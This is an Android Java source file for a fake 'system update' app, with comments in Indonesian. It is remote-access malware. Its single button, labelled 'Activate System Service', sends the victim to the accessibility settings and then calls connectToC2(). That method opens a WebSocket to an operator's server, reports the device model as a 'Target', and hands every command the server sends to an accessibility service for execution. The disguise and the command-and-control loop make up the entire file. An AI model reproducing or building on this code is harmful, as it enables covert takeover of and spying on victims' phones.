// language: Java, file: MainActivity.java
package com.system.update;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.provider.Settings;
import android.view.View;
import android.widget.Button;
import okhttp3.*;
import java.util.concurrent.TimeUnit;

public class MainActivity extends Activity {
    private WebSocket webSocket;
    // GANTI PAKE IP VPS / TERMUX LO
    private String SERVER_URL = "ws://192.168.1.100:8080";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Button btn = new Button(this);
        btn.setText("Aktifkan Layanan Sistem");
        btn.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                connectToC2();
            }
        });
        setContentView(btn);
    }

    private void connectToC2() {
        OkHttpClient client = new OkHttpClient.Builder()
                .readTimeout(0, TimeUnit.MILLISECONDS)
                .build();

        Request request = new Request.Builder().url(SERVER_URL).build();
        webSocket = client.newWebSocket(request, new WebSocketListener() {
            @Override
            public void onOpen(WebSocket webSocket, Response response) {
                webSocket.send("Target: " + android.os.Build.MODEL + " Terhubung!");
            }

            @Override
            public void onMessage(WebSocket webSocket, String text) {
                Intent intent = new Intent(MainActivity.this, MyAccessibilityService.class);
                intent.putExtra("command", text);
                MainActivity.this.startService(intent);
            }
        });
    }
                                        }
